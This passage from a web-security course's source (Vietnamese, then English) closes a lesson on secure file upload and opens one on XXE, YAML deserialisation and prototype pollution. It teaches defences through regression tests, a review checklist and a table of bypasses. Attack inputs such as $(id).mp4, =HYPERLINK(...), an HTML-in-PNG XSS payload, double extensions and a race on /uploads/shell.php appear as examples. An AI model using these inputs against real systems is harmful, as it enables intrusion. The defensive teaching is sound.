  <li><strong>Điều kiện tranh chấp tải-rồi-xoá (Upload-then-delete Race Condition):</strong> Một backend thiết kế sai ghi tệp người dùng vào <code>public/uploads/shell.php</code>, đợi 50 mili-giây sau quét thấy độc mới xoá. Kẻ tấn công chỉ việc bắn liên tục hàng loạt lệnh <code>GET /uploads/shell.php</code> song song trong đúng cửa sổ 50 ms ấy là chạy kịp web shell trước khi bị xoá! <em>Cách sửa:</em> không bao giờ ghi tệp chưa kiểm duyệt vào thư mục công khai — kiểm trong RAM hoặc đưa vào bucket cách ly (Quarantine bucket) riêng tư trước.</li>
  <li><strong>Quét mã độc bất đồng bộ (Quarantine bucket &rarr; Clean bucket — kiến thức mở rộng):</strong> Với tệp đính kèm chia sẻ giữa nhiều người dùng (PDF, Word, Excel, ZIP), magic bytes không thể biết liệu bên trong tệp PDF thật có giấu mã độc hay không. Hãy hình dung mô hình này như <strong>phòng cách ly hành lý ở sân bay trước khi cho vào khu hành khách</strong>: thay vì bắt trình duyệt chờ quay vòng trong lúc quét một tệp PDF nặng, ứng dụng đưa tệp vào một <strong>bucket cách ly (Quarantine bucket)</strong> khoá kín, rồi để lại một phiếu việc trên danh sách chờ (hàng đợi — queue) cho một tiến trình phụ chạy ngầm (worker) dùng phần mềm diệt virus như <strong>ClamAV</strong> kiểm tra. Tệp sạch mới được chép sang <strong>bucket sạch (Clean bucket)</strong> để người khác tải về, còn tệp nhiễm độc bị giữ kín hoặc xoá bỏ. <em>(Lưu ý: đây là kiến thức kiến trúc mở rộng — nếu khái niệm hàng đợi và worker còn mới, bạn sẽ được học chi tiết từ đầu ở khoá <a href="/courses/background-jobs">Queues &amp; Background Jobs</a>.)</em></li>
  <li><strong>Chèn lệnh/công thức qua tên tệp (Filename Injection):</strong> Đưa tên tệp chưa lọc như <code>$(id).mp4</code> hay <code>=HYPERLINK(...)</code> vào lệnh dòng lệnh (FFmpeg) hoặc bảng xuất CSV cho admin sẽ kích hoạt Command Injection (<a href="/courses/web-security/learn?lessonSlug=sec-1-3-lenh">Bài 1.3</a>) hoặc CSV Formula Injection. Dùng khoá UUID do server tự sinh dập tắt tận gốc cả nhóm lỗi này.</li>
</ul>

<p><strong>Cách kỹ sư bảo mật rà tìm lỗ hổng tải file (quy trình phát hiện &amp; kiểm thử):</strong></p>
<div class="lz-flow">
  <div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Liệt kê MỌI cửa tải file</span><span class="lz-d"><code>grep</code> toàn mã nguồn tìm <code>multer</code>, <code>MultipartFile</code>, <code>getSignedUrl</code>, <code>PutObjectCommand</code> và các tuyến nhập từ URL để không bỏ sót cửa ngách.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Thử thủ công trong lab</span><span class="lz-d">Bắn thử MIME giả mạo, <code>.svg</code>/<code>.html</code>, đuôi kép, tên <code>../../</code>, luồng quá cỡ, và đổi khoá R2 của người khác trên <code>/complete</code>.</span></div>
  <div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Quét tự động SAST &amp; DAST</span><span class="lz-d">Chạy quy tắc Semgrep bắt chỗ dùng <code>originalname</code> / <code>path.join</code> không lọc và soi header phản hồi bằng OWASP ZAP (<a href="/courses/web-security/learn?lessonSlug=sec-10-2-cong-cu">Bài 10.2</a>).</span></div>
  <div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Kiểm toán bucket lưu trữ</span><span class="lz-d">Rà chính sách bucket R2/S3, cấu hình CORS, quy tắc tự dọn multipart tải dở (lifecycle), và rà các object cũ xem còn tệp nào mang <code>Content-Type</code> chủ động không.</span></div>
</div>

<p><strong>Vị trí của Bài 6.2 trên bản đồ Chương 6:</strong></p>
<div class="lz-map">
  <div class="lz-node"><span class="lz-badge">6.1</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">SSRF: khi server đi lấy dữ liệu hộ kẻ tấn công</a></div><div class="lz-nsub">Chặn backend gọi nhầm IP nội bộ và Cloud Metadata (<code>169.254.169.254</code>) — tối quan trọng mỗi khi có tính năng "Nhập tệp từ URL".</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.2</span><div class="lz-nbody"><div class="lz-ntitle">Tải file lên an toàn (Bạn đang ở đây)</div><div class="lz-nsub">Soi magic bytes thật, chặn kích thước theo stream &amp; bom pixel, lưu cô lập trên R2/S3 bằng UUID kèm kiểm chủ sở hữu, và cấm thực thi trên cả server lẫn trình duyệt.</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.3</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-3-xml-deser">Phân tích nguy hiểm: XML, YAML, deserialize</a></div><div class="lz-nsub">Bài tiếp theo: điều gì xảy ra khi backend đọc phân tích tệp có cấu trúc như XML/SVG/DOCX (XXE), YAML hoặc JSON độc hại (prototype pollution).</div></div></div>
  <div class="lz-node"><span class="lz-badge">6.4</span><div class="lz-nbody"><div class="lz-ntitle"><a href="/courses/web-security/learn?lessonSlug=sec-6-4-redos">Tự gây từ chối dịch vụ trong code của mình</a></div><div class="lz-nsub">Mở rộng tư duy giới hạn kích thước/tài nguyên sang bẫy regex ReDoS, payload JSON khổng lồ và cạn kiệt CPU/RAM.</div></div></div>
</div>

<h3>8. Khoá chặt bằng bộ test hồi quy upload tự động</h3>
<p>Một bản vá bảo mật mà không có test tự động thì chỉ là lời hứa tạm bợ — chỉ cần một đợt refactor sau đó vô tình mở lại <code>image/svg+xml</code> hoặc xoá nhầm dòng <code>keyBelongsToUser</code> là lỗ hổng lập tức quay lại. Hãy chạy bộ 8 bài test (<code>chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code>) bằng trình chạy <code>node:test</code> tích hợp sẵn trong Node.js (không cần cài thêm gói):</p>
<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs (trích 2 ca tiêu biểu — đủ 8 ca trong tệp)</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import {
  SafeUploadService, MAX_AVATAR_BYTES, MAX_ATTACHMENT_BYTES,
  detectRealFileType, safePresignContentType, readStreamWithByteLimit,
  keyBelongsToUser, buildSafeDownloadHeaders, makePngBuffer,
} from './03-pipeline-upload-chuan-production.mjs';

test('1. Chan HTML gia mao tep .png bang kiem tra magic bytes', () =&gt; {
  const svc = new SafeUploadService();
  const res = svc.uploadAvatar({
    userId: 'u101',
    originalName: 'avatar.png',
    chunks: [Buffer.from('&lt;!DOCTYPE html&gt;&lt;script&gt;alert(1)&lt;/script&gt;')],
  });
  assert.equal(res.status, 415);
  assert.equal(res.code, 'UNKNOWN_FILE_SIGNATURE');
});

test('6. Chan IDOR tren /complete khi nguoi goi truyen key R2 cua nguoi khac (403 KEY_NOT_OWNED)', () =&gt; {
  const svc = new SafeUploadService();
  const presign = svc.requestPresign({
    userId: 'victim_1', originalName: 'slides.pdf', claimedContentType: 'application/pdf',
  });
  svc.simulateR2Put({
    storageKey: presign.storageKey, contentType: presign.signedContentType,
    signedContentType: presign.signedContentType, body: Buffer.from('%PDF-1.7&#92;n'),
  });
  const hijack = svc.completePresignedUpload({
    userId: 'attacker_2', storageKey: presign.storageKey, displayName: 'slides.pdf',
  });
  assert.equal(hijack.status, 403);
  assert.equal(hijack.code, 'KEY_NOT_OWNED');
  assert.equal(keyBelongsToUser('uploads/attacker_2/../victim_1/x.pdf', 'attacker_2'), false);
});</code></pre>
<p>Kết quả chạy thật lệnh <code>node --test chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code>:</p>
<div class="out">✔ 1. Chan HTML gia mao tep .png bang kiem tra magic bytes (0.640708ms)
✔ 2. Chap nhan PNG hop le, sinh key UUID va tra du header chong thuc thi (0.533708ms)
✔ 3. Chan PNG Pixel Flood (50000x50000) ngay tu header IHDR truoc khi giai nen (0.085667ms)
✔ 4. Ngat stream ngay khi tong byte thuc te vuot han muc MAX_AVATAR_BYTES (0.187125ms)
✔ 5. Ha moi noi dung chu dong (HTML, SVG, JS, XML) xuong application/octet-stream khi ky Presigned URL (0.084875ms)
✔ 6. Chan IDOR tren /complete khi nguoi goi truyen key R2 cua nguoi khac (403 KEY_NOT_OWNED) (0.222625ms)
✔ 7. Xoa ngay object qua co khoi R2 trong /complete de tranh ton dong rac vinh vien (0.106708ms)
✔ 8. Trung hoa CRLF header injection va ky tu la trong Content-Disposition (0.064917ms)
ℹ tests 8
ℹ suites 0
ℹ pass 8
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 65.314208</div>

<h3>9. Ở công ty làm thế nào</h3>
<p>Khi một lập trình viên backend mở Pull Request thêm hoặc sửa tính năng tải file ở công ty thật, người duyệt mã (reviewer) sẽ rà lần lượt theo checklist 6 điểm sau:</p>
<ol>
  <li><strong>Một module chính sách tải file dùng chung:</strong> Mọi cửa vào (multipart trực tiếp, Presigned URL và Nhập từ URL) có cùng đi qua một hàm kiểm danh sách trắng / hạ cấp nội dung chủ động không?</li>
  <li><strong>Không bao giờ tin siêu dữ liệu từ client:</strong> Đã soi magic bytes (kèm tái mã hoá Sharp/libvips cho ảnh) chưa? Khoá lưu trữ có do máy chủ tự sinh dạng <code>prefix/{userId}/{uuid}.{safeExt}</code> còn tên hiển thị lưu riêng trong PostgreSQL không?</li>
  <li><strong>Giới hạn kích thước &amp; pixel nhiều lớp:</strong> Đã đặt ngưỡng ở Nginx, Multer/Spring multipart, <code>limitInputPixels</code> của Sharp, VÀ xác minh <code>HeadObject</code> trên R2/S3 kèm xoá ngay nếu vượt ngưỡng chưa?</li>
  <li><strong>Cấm thực thi trên cả máy chủ lẫn trình duyệt:</strong> Tệp có nằm trên R2/S3 tách khỏi webroot, trả từ tên miền cát riêng (hoặc link ký ngắn hạn cho tệp riêng tư), kèm đủ <code>nosniff</code>, <code>Content-Disposition: attachment</code> và <code>CSP: default-src 'none'; sandbox</code> không?</li>
  <li><strong>Kỷ luật quyền sở hữu &amp; dọn rác:</strong> Các tuyến <code>/complete</code>, tải về, xoá và cron dọn dẹp có đều kiểm <code>keyBelongsToUser</code> không? Bucket R2/S3 đã bật quy tắc vòng đời (lifecycle rule) tự huỷ tải dở và dọn tệp mồ côi chưa?</li>
  <li><strong>Cô lập worker xử lý media / diệt virus:</strong> Nếu tính năng xử lý video, PDF hay giải nén (FFmpeg, ImageMagick, unzip, ClamAV), nó có chạy bất đồng bộ trong container worker riêng với giới hạn CPU/RAM/thời gian, ổ đĩa chỉ đọc và kiểm chống Zip Slip không?</li>
</ol>

<p><strong>Bảng so sánh những cách vá tưởng là đủ (nhưng VẪN HỞ) với cách làm chuẩn production:</strong></p>
<table>
  <thead>
    <tr>
      <th>Cách làm CHƯA ĐỦ mà nhiều người tưởng đủ (VẪN HỞ)</th>
      <th>Kẻ tấn công vượt qua thế nào</th>
      <th>Cách làm đúng chuẩn production</th>
    </tr>
  </thead>
  <tbody>
    <tr>
      <td>Chỉ đặt <code>&lt;input accept="image/png"&gt;</code> và kiểm dung lượng bằng JS ở React</td>
      <td>Gửi thẳng yêu cầu HTTP bằng <code>curl</code> hoặc Postman vào API backend</td>
      <td>Kiểm bắt buộc ở phía máy chủ + đặt chốt ở Nginx và tầng R2/S3</td>
    </tr>
    <tr>
      <td>Kiểm <code>file.mimetype.startsWith('image/')</code></td>
      <td>Gửi mã HTML/JS kèm header giả <code>image/png</code>, hoặc gửi <code>image/svg+xml</code> (Stored XSS)</td>
      <td>Đọc magic bytes nhị phân đối chiếu danh sách trắng chặt (chỉ PNG/JPEG/WebP cho ảnh)</td>
    </tr>
    <tr>
      <td>Chặn danh sách đen các đuôi nguy hiểm (<code>.php</code>, <code>.exe</code>, <code>.js</code>)</td>
      <td>Tải lên <code>.phtml</code>, <code>.svg</code>, <code>.xhtml</code>, <code>.mjs</code>, chữ hoa <code>.PHP</code>, hoặc đuôi kép <code>a.php.jpg</code></td>
      <td>Danh sách trắng chặt theo tính năng + sinh khoá UUID (vứt bỏ hoàn toàn đuôi gốc của client)</td>
    </tr>
    <tr>
      <td>Chỉ kiểm magic bytes mà không tái mã hoá ảnh hay đặt header an toàn</td>
      <td>Tải lên polyglot <code>GIF89a&lt;script&gt;...</code> hoặc bom pixel PNG 50.000&times;50.000</td>
      <td>Kiểm số điểm ảnh + tái mã hoá ảnh qua Sharp + trả về kèm <code>nosniff</code> và tên miền cát riêng</td>
    </tr>
    <tr>
      <td>Kiểm <code>req.headers['content-length'] &lt;= MAX</code></td>
      <td>Gửi dạng <code>Transfer-Encoding: chunked</code> (không có header <code>Content-Length</code>) — hoặc khai gian trường/header kích thước tự báo — để vượt chốt và bơm tràn RAM</td>
      <td>Đếm byte thực tế theo từng mảnh stream và ngắt ngay lập tức + Nginx <code>client_max_body_size</code></td>
    </tr>
    <tr>
      <td>Khoá kỹ Multer nhưng ký nguyên <code>ContentType</code> client khai ở tuyến Presigned URL</td>
      <td>Xin URL ký sẵn với <code>ContentType: text/html</code> hoặc <code>image/svg+xml</code></td>
      <td>Đưa mọi tuyến presign qua <code>safePresignContentType()</code> hạ nội dung chủ động về <code>application/octet-stream</code></td>
    </tr>
    <tr>
      <td>Kiểm regex <code>^uploads/.*&#92;.mp4$</code> ở tuyến <code>/complete</code> mà không kiểm chủ</td>
      <td>Nộp khoá R2 của người khác để chiếm quyền hoặc kích hoạt cron xoá mất tệp của họ</td>
      <td>Kiểm <code>keyBelongsToUser(key, req.user.id)</code> ở <code>/complete</code>, tải về, xoá và cron</td>
    </tr>
    <tr>
      <td>Lưu tệp vào <code>public/uploads/</code> rồi quét bất đồng bộ sau vài chục ms mới xoá</td>
      <td>Tranh thủ cửa sổ thời gian (race condition) chạy tệp trước khi xoá, hoặc làm đầy đĩa sập CSDL</td>
      <td>Không bao giờ ghi tệp chưa kiểm vào webroot; dùng R2/S3 + luồng Quarantine sang Clean bucket</td>
    </tr>
  </tbody>
</table>

<h3>10. Phỏng vấn viên sẽ hỏi</h3>
<ol>
  <li><strong>"Hãy thiết kế luồng tải ảnh đại diện và tài liệu đính kèm an toàn cho ứng dụng Node.js + Next.js. Nói rõ từng lớp."</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Tách luồng ảnh nhỏ (qua backend bằng Multer giới hạn stream &rarr; kiểm magic bytes &rarr; chặn bom pixel &rarr; tái mã hoá bằng Sharp sang WebP xoá sạch EXIF &rarr; lưu lên R2/S3 dưới khoá <code>uploads/{userId}/{uuid}.webp</code>) khỏi luồng tài liệu/video lớn (cấp Presigned URL thời hạn ngắn 5–15 phút với key do server tự sinh và <code>safePresignContentType</code> hạ HTML/SVG/JS/XML về <code>application/octet-stream</code> &rarr; client PUT thẳng lên R2 &rarr; <code>/complete</code> kiểm <code>keyBelongsToUser</code> + <code>HeadObject</code> kích thước và gọi <code>DeleteObject</code> ngay nếu quá cỡ). Khi tải về, luôn trả <strong><code>Content-Type</code> do server quyết định từ danh sách trắng</strong> (hạ loại ngoài danh sách/chủ động xuống <code>application/octet-stream</code>) từ một <strong>bucket/tên miền riêng không cookie</strong> (ví dụ <code>cdn-user-content.example.com</code> tách khỏi <code>app.example.com</code> để Same-Origin Policy chặn XSS trong tệp tải lên đọc cookie hay API của app chính — hoặc Presigned GET ngắn hạn cho tệp riêng tư), kèm <code>X-Content-Type-Options: nosniff</code>, <code>Content-Disposition: attachment</code> và <code>CSP: default-src 'none'; sandbox</code>.</li>
  <li><strong>"Dự án của bọn anh đã dùng thư viện kiểm magic bytes (<code>file-type</code>) rồi. Tại sao vẫn có thể bị tấn công?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Vì 4 lý do: (1) tệp polyglot vừa có magic bytes thật vừa giấu HTML/JS/PHP bên trong; (2) ảnh PNG hoặc tệp ZIP hợp lệ vẫn có thể là bom pixel / Zip Bomb làm tràn RAM lúc giải mã; (3) các định dạng hợp lệ như SVG, HTML, PDF vẫn có thể mang mã độc chạy trên trình duyệt nếu trả trực tiếp trên cùng origin; và (4) trình xử lý gốc như ExifTool (<code>CVE-2021-22204</code>) hay ImageMagick (<code>CVE-2016-3714</code>) có thể dính lỗi RCE khi đọc chính ảnh hợp lệ. Do đó vẫn cần tái mã hoá ảnh, chặn pixel, tách tên miền/bucket, đặt header tải về và cô lập worker xử lý.</li>
  <li><strong>"Dùng S3/R2 Presigned URL để tải file trực tiếp thì hay mắc những lỗ hổng bảo mật nào?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Bốn bẫy lớn nhất: (1) ký nguyên <code>Content-Type</code> do client gửi khiến kẻ xấu đẩy được HTML/SVG thực thi lên bucket media (phải lọc qua <code>safePresignContentType()</code> — R2/S3 trả <code>403</code> nếu header PUT thật bị sửa lệch với chữ ký); (2) để client chọn key đích hoặc đặt TTL quá dài thay vì chỉ ký đúng một key do server tự sinh với hạn ngắn 5–15 phút; (3) quên kiểm quyền sở hữu khoá ở tuyến <code>/complete</code> dẫn tới IDOR/BOLA chiếm hoặc xoá tệp của người khác; và (4) tưởng R2 dùng được policy <code>content-length-range</code> của Presigned POST — chính sách đó chỉ có trên AWS S3, còn trên Cloudflare R2 (và PUT ký sẵn nói chung) phải kiểm kích thước thật bằng <code>HeadObject</code> ở <code>/complete</code> rồi gọi <code>DeleteObject</code> ngay nếu quá cỡ.</li>
  <li><strong>"Zip Slip là gì và em phòng chống nó trong Node.js hoặc Java như thế nào?"</strong><br>
  <em>Gợi ý trả lời ngắn:</em> Zip Slip (CWE-22) xảy ra khi giải nén tệp lưu trữ (<code>.zip</code>/<code>.tar</code>) chứa các mục con đặt tên kiểu <code>../../../../etc/...</code> mà code nối thẳng vào thư mục đích không kiểm soát, gây ghi đè tệp tuỳ ý trên máy chủ. Cách vá: chuẩn hoá đường dẫn đầy đủ của từng mục con (<code>path.resolve</code> / <code>Path.normalize</code>) và khẳng định nó bắt đầu bằng thư mục gốc giải nén + dấu phân cách trước khi ghi đĩa, đồng thời giới hạn tổng số byte giải nén và số lượng tệp con để chặn luôn Zip Bomb.</li>
</ol>

<h3>🧪 Thực hành (15–20 phút)</h3>
<div class="callout ok">
  <ol>
    <li>Mở tệp <code>chay/sec-6-2-upload/03-pipeline-upload-chuan-production.mjs</code> và tìm dòng ghi chú <code>// TODO (Bai tap Thuc hanh)</code> bên trong hàm <code>detectRealFileType(buf)</code>. Hãy bổ sung một nhánh kiểm tra rõ ràng nhận diện magic bytes của tệp nén ZIP (4 byte đầu <code>0x50, 0x4b, 0x03, 0x04</code>) và trả về <code>{ ok: false, reason: 'ARCHIVE_NOT_ALLOWED' }</code> trước khi rơi xuống nhánh <code>UNKNOWN_FILE_SIGNATURE</code>.</li>
    <li>Mở tệp <code>chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code> và viết thêm <strong>Test #9</strong> kiểm chứng rằng khi gửi một buffer bắt đầu bằng <code>Buffer.from([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00])</code> mang tên giả <code>avatar.png</code> vào <code>svc.uploadAvatar(...)</code>, hàm trả về đúng <code>status: 415</code> và <code>code: 'ARCHIVE_NOT_ALLOWED'</code>.</li>
    <li>Chạy lệnh <code>node --test chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code> và kiểm tra cả 9 bài test đều xanh.</li>
    <li>Trên máy tính cá nhân của bạn, mở một terminal chạy <code>node chay/sec-6-2-upload/05-lab-upload-http-cuc-bo.mjs</code>, mở terminal thứ hai chạy lệnh <code>curl</code> gửi HTML giả mạo PNG ở Mục 6 để tận mắt thấy HTTP <code>415 UNKNOWN_FILE_SIGNATURE</code> trả về từ <code>127.0.0.1:18565</code>.</li>
  </ol>
  <p><strong>Đạt khi:</strong> lệnh <code>node --test chay/sec-6-2-upload/04-test-hoi-quy-upload.mjs</code> in ra <code>tests 9</code>, <code>pass 9</code>, <code>fail 0</code>, và lệnh <code>curl</code> cục bộ tới <code>127.0.0.1:18565</code> trả mã HTTP <code>415</code> kèm mã lỗi <code>"UNKNOWN_FILE_SIGNATURE"</code>.</p>
</div>

<h3>🗂 Thuật ngữ trong bài</h3>
<div class="kv-grid">
  <div class="kv"><span class="k">Magic bytes (Byte ma thuật / Chữ ký tệp)</span><span class="v">Chuỗi byte cố định ở ngay đầu mỗi định dạng nhị phân (như <code>89 50 4E 47</code> của PNG) dùng để nhận diện kiểu tệp thật thay vì tin tên tệp hay header HTTP.</span></div>
  <div class="kv"><span class="k">Active content (Nội dung chủ động)</span><span class="v">Các định dạng trình duyệt có thể thực thi thành mã lệnh hoặc trang động (HTML, SVG, JavaScript, XML, SWF), dễ gây Stored XSS nếu trả trực tiếp trên cùng tên miền ứng dụng.</span></div>
  <div class="kv"><span class="k">Polyglot file (Tệp đa định dạng)</span><span class="v">Tệp được chế sao cho hợp lệ cùng lúc ở hai định dạng (ví dụ mở đầu bằng <code>GIF89a</code> nhưng thân nhúng <code>&lt;script&gt;</code>), qua mặt bộ kiểm chỉ đọc magic bytes.</span></div>
  <div class="kv"><span class="k">Pixel Flood / Zip Bomb (Bom điểm ảnh / Bom nén)</span><span class="v">Tệp ảnh hoặc tệp nén dung lượng rất nhỏ nhưng bung ra hàng gigabyte trong RAM hoặc ổ đĩa khi giải mã/giải nén, làm sập máy chủ (DoS).</span></div>
  <div class="kv"><span class="k">Presigned URL (Đường dẫn ký sẵn)</span><span class="v">URL R2/S3 có chữ ký mật mã và thời hạn ngắn cho phép client tải lên/tải xuống trực tiếp kho lưu trữ đối tượng với đường dẫn và header bị khoá cứng.</span></div>
  <div class="kv"><span class="k">Content-Disposition: attachment (Header ép tải về)</span><span class="v">Header phản hồi HTTP yêu cầu trình duyệt lưu tệp xuống ổ đĩa thay vì mở hiển thị trực tiếp bên trong tab trình duyệt.</span></div>
  <div class="kv"><span class="k">Zip Slip (Lỗi đi ngược thư mục khi giải nén — CWE-22)</span><span class="v">Lỗ hổng khi tệp nén chứa đường dẫn <code>../../</code> thoát khỏi thư mục giải nén và ghi đè tệp tuỳ ý trên máy chủ.</span></div>
  <div class="kv"><span class="k">Quarantine bucket (Kho cách ly)</span><span class="v">Bucket lưu trữ riêng tư nơi tệp chưa đáng tin đáp xuống đầu tiên để worker quét virus/xử lý media bất đồng bộ trước khi chuyển sang bucket sạch.</span></div>
</div>

<h3>📌 Tóm tắt</h3>
<ul>
  <li>Tuyệt đối không tin tên tệp, phần mở rộng, header <code>Content-Type</code> hay số kích thước client tự khai (và đừng mặc định luồng HTTP chunked luôn có <code>Content-Length</code>) — kiểm tra trên giao diện chỉ để cải thiện trải nghiệm người dùng.</li>
  <li>Xác minh kiểu tệp thật bằng cách đọc magic bytes đối chiếu danh sách trắng chặt theo từng tính năng, kiểm giới hạn số điểm ảnh trước khi giải mã, và tái mã hoá ảnh (ví dụ bằng Sharp) để phá polyglot và xoá siêu dữ liệu EXIF.</li>
  <li>Giới hạn kích thước ở nhiều lớp: reverse proxy Nginx, đếm byte trực tiếp theo luồng ở Multer/Spring (không ôm không giới hạn vào RAM), giới hạn pixel ở bộ giải mã ảnh, và kiểm <code>HeadObject</code> trên R2/S3 kèm xoá ngay object quá cỡ.</li>
  <li>Lưu tệp người dùng trên Object Storage (Cloudflare R2 / AWS S3) dưới khoá UUID do máy chủ tự sinh (<code>uploads/{userId}/{uuid}.{ext}</code>) thay vì lưu trong webroot cục bộ, giữ tên hiển thị riêng trong PostgreSQL.</li>
  <li>Ép MỌI đường tải file (multipart, Presigned URL, Nhập từ URL) đi qua duy nhất một chốt kiểm tập trung hạ nội dung chủ động (HTML/SVG/JS/XML) về <code>application/octet-stream</code> và kiểm <code>keyBelongsToUser</code> ở tuyến <code>/complete</code> lẫn cron dọn rác.</li>
  <li>Không bao giờ thực thi tệp tải lên trên cả máy chủ lẫn trình duyệt: phân phát tệp từ tên miền cát tách biệt kèm <code>X-Content-Type-Options: nosniff</code>, <code>Content-Disposition: attachment</code> đã làm sạch CRLF, và <code>Content-Security-Policy: default-src 'none'; sandbox</code>.</li>
</ul>

<a class="link-card" href="https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">OWASP File Upload Cheat Sheet</span><span class="lc-sub">Tài liệu chuẩn production về danh sách trắng định dạng, xử lý tên tệp, giới hạn kích thước, cô lập lưu trữ và quy trình quét mã độc.</span></span>
</a>
<a class="link-card" href="https://portswigger.net/web-security/file-upload" target="_blank" rel="noopener">
  <span class="lc-ico">🧪</span>
  <span class="lc-body"><span class="lc-title">PortSwigger Web Security Academy — File upload vulnerabilities</span><span class="lc-sub">Chuỗi bài lab thực hành tương tác về vượt kiểm MIME, polyglot, đi ngược thư mục và chặn web shell trong môi trường an toàn.</span></span>
</a>
<a class="link-card" href="https://cwe.mitre.org/data/definitions/434.html" target="_blank" rel="noopener">
  <span class="lc-ico">🏛️</span>
  <span class="lc-body"><span class="lc-title">MITRE CWE-434 — Unrestricted Upload of File with Dangerous Type</span><span class="lc-sub">Đặc tả chính thức về điểm yếu tải tệp kiểu nguy hiểm, hệ quả tấn công và các biện pháp giảm thiểu được dẫn trong bản tin CVE.</span></span>
</a>
<a class="link-card" href="https://owasp.org/Top10/2025/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡️</span>
  <span class="lc-body"><span class="lc-title">OWASP Top 10:2025</span><span class="lc-sub">Bảng phân loại OWASP Top 10 mới nhất, giúp bạn thấy cách lỗi tải file trải dài qua A06 Thiết kế không an toàn, A02 Cấu hình sai, A01 Phân quyền hỏng và A05 Injection.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Content-Disposition" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">MDN — Header HTTP Content-Disposition</span><span class="lc-sub">Cú pháp chuẩn để ép trình duyệt tải tệp về ổ đĩa (<code>attachment</code>) và tránh sai sót chèn header qua tên tệp.</span></span>
</a>
<a class="link-card" href="https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/X-Content-Type-Options" target="_blank" rel="noopener">
  <span class="lc-ico">🔒</span>
  <span class="lc-body"><span class="lc-title">MDN — X-Content-Type-Options (nosniff)</span><span class="lc-sub">Cách trình duyệt thực thi <code>nosniff</code> để chặn tấn công đoán kiểu MIME trên tệp người dùng tải lên.</span></span>
</a>
<a class="link-card" href="/courses/object-storage">
  <span class="lc-ico">☁️</span>
  <span class="lc-body"><span class="lc-title">Khoá học: Object Storage (Cloudflare R2)</span><span class="lc-sub">Học sâu về bucket, Presigned PUT/GET URL, CORS, quy tắc dọn tệp tự động và phân phát media an toàn trên R2.</span></span>
</a>
<a class="link-card" href="/courses/media-processing">
  <span class="lc-ico">🖼️</span>
  <span class="lc-body"><span class="lc-title">Khoá học: Media Processing (Sharp + FFmpeg)</span><span class="lc-sub">Hướng dẫn tái mã hoá ảnh bằng Sharp, xoá siêu dữ liệu EXIF và xử lý video an toàn trong worker cô lập.</span></span>
</a>
</div>
`,
    },
    {
      title: "6.3 — Dangerous parsing: XML, YAML, deserialisation|||6.3 — Phân tích nguy hiểm: XML, YAML, deserialize",
      slug: "sec-6-3-xml-deser",
      type: "LESSON",
      isFreePreview: true,
      description: "Hiểu tận gốc nhóm lỗ hổng phân tích cú pháp nguy hiểm: XXE (CWE-611, OWASP A02:2025) và XML Bomb (CWE-776), YAML/giải tuần tự hoá không an toàn (CWE-502, OWASP A08:2025), và Prototype Pollution trong JavaScript/Node.js (CWE-1321); thực hành mô phỏng cơ chế XXE/YAML/deserialize, chạy thật Prototype Pollution trên V8/Node.js, vá chuẩn production trên cả Node.js lẫn Spring Boot, kèm 8 test hồi quy.",
      content: `
<div class="ml-en">
<span class="eyebrow">Chapter 6 · Lesson 6.3 · SSRF, file uploads and dangerous parsing</span>
<h2>When data pretends to be code — XXE, unsafe YAML/deserialisation, and Prototype Pollution</h2>
<p class="lead">Every backend developer calls a parser dozens of times a week — reading JSON from an API body, importing an XML invoice or spreadsheet, loading a YAML configuration, or merging user preferences into an object. It feels harmless because you think you are only reading <em>passive data</em>. Yet when a parser is misconfigured or designed to reconstruct live executable objects, an attacker's innocent-looking document turns into local file reads, internal network requests (<a href="/courses/web-security/learn?lessonSlug=sec-6-1-ssrf">SSRF</a>), memory bombs, global privilege escalation, or full Remote Code Execution (RCE). This lesson unites three major dangerous-parsing families: <strong>XXE (XML External Entity)</strong> (<strong>CWE-611</strong>; mapped in <strong>OWASP Top 10:2025</strong> to <strong>A02:2025 Security Misconfiguration</strong>, previously <strong>A05:2021</strong> and standalone <strong>A4:2017</strong>) along with <strong>XML Bombs (CWE-776)</strong>; <strong>unsafe YAML and Insecure Deserialisation</strong> (<strong>CWE-502</strong>; <strong>A08:2025 Software or Data Integrity Failures</strong>, same slot <strong>A08:2021</strong>, formerly <strong>A8:2017</strong>); and JavaScript's signature hazard, <strong>Prototype Pollution</strong> (<strong>CWE-1321</strong>). You will run local Node.js mechanism simulations for XXE/XML Bomb and unsafe YAML/deserialisation, watch real Prototype Pollution execute directly on the V8 engine (including Node.js's <code>--disable-proto=throw</code> flag), patch every boundary properly in both Node.js and Spring Boot, and lock the fixes down with eight automated regression tests.</p>

<div class="callout warn"><strong>Ethical boundary first:</strong> every XML attack, YAML tag payload, deserialisation gadget, and Prototype Pollution demo in this lesson runs strictly inside local Node.js scripts (using disposable temp files in <code>os.tmpdir()</code>) or on <code>127.0.0.1</code> on your own machine. Never send XXE probes, XML bombs, YAML gadgets, or <code>__proto__</code> payloads to any university portal, classmate's VPS, or production API without explicit written permission.</div>

<h3>1. Why merely "reading data" can lose your entire server (from zero)</h3>
